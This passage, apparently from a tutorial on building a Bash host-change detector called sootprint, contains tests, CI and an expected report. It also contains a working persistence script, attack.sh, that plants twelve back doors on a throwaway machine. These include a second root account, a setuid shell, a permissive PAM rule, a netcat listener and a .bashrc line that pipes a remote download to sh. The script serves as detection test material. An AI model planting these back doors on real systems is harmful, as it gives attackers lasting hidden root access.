# attack.sh: twelve ways to keep a door open. ONLY for a practice machine that you can throw away.
set -euo pipefail
if [ "$(id -u)" != 0 ] || [ "${1:-}" != "$(uname -n)" ]; then
  echo "to break this machine, run as root: $0 $(uname -n)" >&2; exit 2
fi
cd /
useradd -o -u 0 -M -s /bin/bash systemd-helper                                             # 1 a second root
ssh-keygen -qt ed25519 -N '' -C mallory -f /tmp/k; mkdir -p /home/ubuntu/.ssh
cat /tmp/k.pub >>/home/ubuntu/.ssh/authorized_keys; rm /tmp/k*                             # 2 a key
cp /bin/bash /var/tmp/.cache; chmod 4755 /var/tmp/.cache                                   # 3 a shell with root's rights
echo '* * * * * /var/tmp/.cache' >/tmp/c; crontab -u www-data /tmp/c; rm /tmp/c            # 4 a cron job
printf '[Service]\nExecStart=/bin/sleep infinity\n[Install]\nWantedBy=multi-user.target\n' >/etc/systemd/system/dbus-org.service
systemctl enable -q dbus-org.service                                                       # 5 a service
echo '(curl -s http://198.51.100.23/x | sh &) 2>/dev/null' >>/home/ubuntu/.bashrc          # 6 when ubuntu logs in
printf '#!/bin/sh\nexec /usr/bin/last-real "$@"\n' >/usr/bin/lsof                          # 7 a program replaced
cp "$(readlink -f "$(command -v python3)")" /usr/local/bin/pyhton; setcap cap_setuid+ep /usr/local/bin/pyhton  # 8 a single right of root
systemd-run -q --unit=nm-applet nc -lk 0.0.0.0 31337                                       # 9 a listener
echo 'ubuntu ALL=(ALL) NOPASSWD: ALL' >/etc/sudoers.d/README2; chmod 440 /etc/sudoers.d/README2  # 10 a sudo rule
echo 'auth sufficient pam_permit.so' | cat - /etc/pam.d/su >/tmp/su; cat /tmp/su >/etc/pam.d/su; rm /tmp/su  # 11 any password will do
cp /usr/bin/python3 /tmp/x; /tmp/x -c "import time; time.sleep(7200)" & sleep 1; rm /tmp/x      # 12 a program without a file
```
:::

:::solution tests/report.expected
```text
1 of 3 machines are as approved

== web1
ALARM  key bo/two is new
        | bo@laptop
        (somebody can log in with a different key)
1 alarm, 0 notices

== down
ALARM  never seen: ssh: connect to host down port 22: Connection timed out

seal web1 <seal>
seal web2 <seal>
seal down <seal>
```
:::

:::solution tests/test_collect.sh
```bash
# shellcheck shell=bash
# A small made-up machine, so that the tests give the same answer everywhere.

machine() {
  mkdir -p m/etc/ssh m/home/ada/.ssh m/usr/bin
  printf 'root:x:0:0:root:/root:/bin/bash\nada:x:1000:1000::/home/ada:/bin/bash\n' >m/etc/passwd
  printf 'root:!:20000::::::\nada::20000::::::\n' >m/etc/shadow
  printf 'root:x:0:\nsudo:x:27:ada\n' >m/etc/group
  export SOOT_ROOT=$PWD/m
}

# fake NAME LINE...: a program in the PATH that does these lines
fake() {
  mkdir -p bin
  { echo '#!/bin/sh'; printf '%s\n' "${@:2}"; } >"bin/$1"
  chmod +x "bin/$1"; export PATH=$PWD/bin:$PATH
}

# show KIND: the facts of one kind, with | in place of the tabs
show() { soot collect "$1" | grep "^$1" | tr '\t' '|'; }

test_an_account_without_a_password_is_seen() {
  machine
  same "account|ada|uid=1000 gid=1000 home=/home/ada shell=/bin/bash password=none
account|root|uid=0 gid=0 home=/root shell=/bin/bash password=locked" "$(show account)"
}

test_members_of_a_group() {
  machine
  has "group|sudo|gid=27 members=ada" "$(show group)"
}

test_a_key_is_named_by_its_fingerprint() {
  machine
  ssh-keygen -qt ed25519 -N '' -C 'ada@laptop' -f k
  { echo "# my keys"; echo; echo "from=\"192.0.2.0/24\" $(cat k.pub)"; } >m/home/ada/.ssh/authorized_keys
  same "key|ada/$(ssh-keygen -lf k.pub | cut -d ' ' -f 2)|from=\"192.0.2.0/24\" | ada@laptop" "$(show key)"
}

test_the_last_key_counts_without_a_newline_too() {
  machine
  ssh-keygen -qt ed25519 -N '' -C hidden -f k
  printf '%s' "$(cat k.pub)" >m/home/ada/.ssh/authorized_keys
  has "| hidden" "$(show key)"
}

test_a_program_with_the_rights_of_its_owner() {
  machine
  echo hello >m/usr/bin/tool; chmod 4755 m/usr/bin/tool
  echo hello >m/usr/bin/other; chmod 755 m/usr/bin/other
  local hash; hash=$(echo hello | sha256sum | cut -c 1-32)
  has "suid|/usr/bin/tool|mode=4755 owner=$(id -un):$(id -gn) sha256=$hash" "$(show suid)"
  same 1 "$(show suid | wc -l)"
}

test_a_name_cannot_forge_a_fact() {
  machine
  mkdir "m/etc/x"$'\n'"port"$'\t'"tcp"
  touch "m/etc/x"$'\n'"port"$'\t'"tcp/0.0.0.0:22"$'\t'"sshd"
  soot collect file >s
  soot check s
  same "" "$(grep '^port' s || true)"
  has '/etc/x\nport\ttcp/0.0.0.0:22\tsshd' "$(cat s)"
}

test_a_kind_that_cannot_be_read_is_unknown_and_not_empty() {
  machine
  rm m/etc/shadow
  soot collect account group >s
  has "unknown"$'\t'"account"$'\t' "$(cat s)"
  same "" "$(grep '^account' s || true)"
  has "looked"$'\t'"group"$'\t'"2" "$(cat s)"
}

test_a_failure_in_the_middle_counts() {
  machine
  fake systemctl 'echo "ssh.service enabled enabled"; echo "lost the connection" >&2; exit 1'
  soot collect unit >s
  has "unknown"$'\t'"unit"$'\t'"lost the connection" "$(cat s)"
  same "" "$(grep '^unit' s || true)"
}

test_a_collector_that_hangs_is_stopped() {
  machine
  fake systemctl 'exec sleep 60'
  SOOT_PATIENCE=1 soot collect unit >s
  has "unknown"$'\t'"unit"$'\t'"took too long" "$(cat s)"
}

test_an_unknown_kind_is_a_mistake() {
  machine
  fails soot collect acount
  has "there's no kind 'acount'" "$(cat out)"
}

test_files_that_run_when_somebody_logs_in() {
  machine
  echo 'echo hi' >m/home/ada/.bashrc; mkdir -p m/var/spool/cron/crontabs; echo x >m/var/spool/cron/crontabs/ada
  local all; all=$(show file | cut -d '|' -f 2)
  has "/home/ada/.bashrc" "$all"; has "/var/spool/cron/crontabs/ada" "$all"; has "/etc/passwd" "$all"
}

test_links_and_strange_names() {
  machine
  ln -s "/nowhere at all" m/etc/link; echo a >"m/etc/two words"; echo b >"m/etc/line"$'\n'"break"
  local all; all=$(show file)
  has "file|/etc/link|link=/nowhere at all" "$all"
  has "file|/etc/two words|mode=" "$all"; has "owner=$(id -un):$(id -gn) sha256=$(echo a | sha256sum | cut -c 1-32)" "$all"
  has "file|/etc/line\\nbreak|mode=" "$all"; has "sha256=$(echo b | sha256sum | cut -c 1-32)" "$all"
}

test_altered_programs() {
  machine
  fake dpkg 'echo "??5??????   /usr/bin/ls"' 'echo "??5?????? c /etc/x"' 'echo "missing     /usr/share/man/x.gz"' \
    'echo "missing     /usr/bin/w"' 'exit 1'
  same "altered|/usr/bin/ls|??5??????
altered|/usr/bin/w|missing" "$(show altered)"
}

test_dpkg_that_breaks_is_not_all_well() {
  machine
  fake dpkg 'echo "the database is locked" >&2; exit 2'
  has "unknown"$'\t'"altered"$'\t'"the database is locked" "$(soot collect altered)"
}
```
:::

:::solution tests/test_nightly.sh
```bash
# shellcheck shell=bash
# shellcheck disable=SC1091
. "$HERE/test_fleet.sh"

test_the_report_is_the_one_we_approved() {
  world web1 web2 down
  soot visit; soot approve web1 "ok"; soot approve web2 "ok"
  printf 'file\t/etc/motd\tmode=644 sha256=2\nkey\tada/one\tx\nkey\tbo/two\t| bo@laptop\nlooked\tfile\t1\n' >web1.facts
  fails soot nightly
  sed -E 's/[0-9]{4}-[0-9-]+T[0-9:]+Z/<time>/; s/[0-9a-f]{64}/<seal>/' store/report >got
  if [ -n "${APPROVE:-}" ]; then cp got "$HERE/report.expected"; fi
  same "$(cat "$HERE/report.expected")" "$(cat got)"
}

test_a_quiet_night() {
  world web1
  soot visit; soot approve web1 "ok"
  soot nightly
  same "1 of 1 machines are as approved" "$(head -n 1 store/report)"
}

test_the_report_is_handed_on_even_when_all_is_well() {
  world web1
  soot visit; soot approve web1 "ok"
  # shellcheck disable=SC2016  # the script expands it
  printf '#!/bin/sh\necho "status $1"; head -n 1\n' >tell; chmod +x tell
  has "status 0
1 of 1 machines" "$(SOOT_TELL=$PWD/tell soot nightly)"
}

test_the_seals_in_the_report_are_real() {
  world web1
  soot visit; soot approve web1 "ok"; soot nightly
  has "your seal is number 3" "$(soot verify web1 "$(sed -n 's/^seal web1 //p' store/report)")"
}

test_no_file_but_facts_looks_at_the_machine() {
  # the design as a test: these files may use only text tools
  same "" "$(grep -nE '\b(find|ss|systemctl|dpkg|getcap|ssh|curl)\b' "$HERE"/../lib/{facts,compare}.sh | grep -v '#' || true)"
}
```
:::

:::solution .github/workflows/check.yml
```yaml
name: check
on: [push, pull_request]
permissions:
  contents: read
jobs:
  check:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v7
      - run: shellcheck -x sootprint install.sh lib/*.sh tests/*.sh
      - run: bash tests/run.sh
      - run: sudo ./sootprint collect >snapshot && ./sootprint check snapshot
      - run: '! grep "^unknown" snapshot'
```
:::

## Self-check

- [ ] I can name eight places in Linux where something can start by itself
- [ ] I know what my tool can't see, and I've written it down
- [ ] I can install a new version without a moment in which half of it is there
- [ ] I know why a quiet night needs a report, too
- [ ] All 53 tests pass

> [!CHECK]
> After `attack.sh`, your report has an alarm for eleven of the twelve back doors. After you've thrown the machine away and built it again, it's quiet.

You've finished level 1. sootprint has about 500 lines of Bash in parts that each do one job, and you've tested what happens when things go wrong. In level 2, you go one step further. Knowing that a server has changed is good. A server that **puts itself right** again is better.
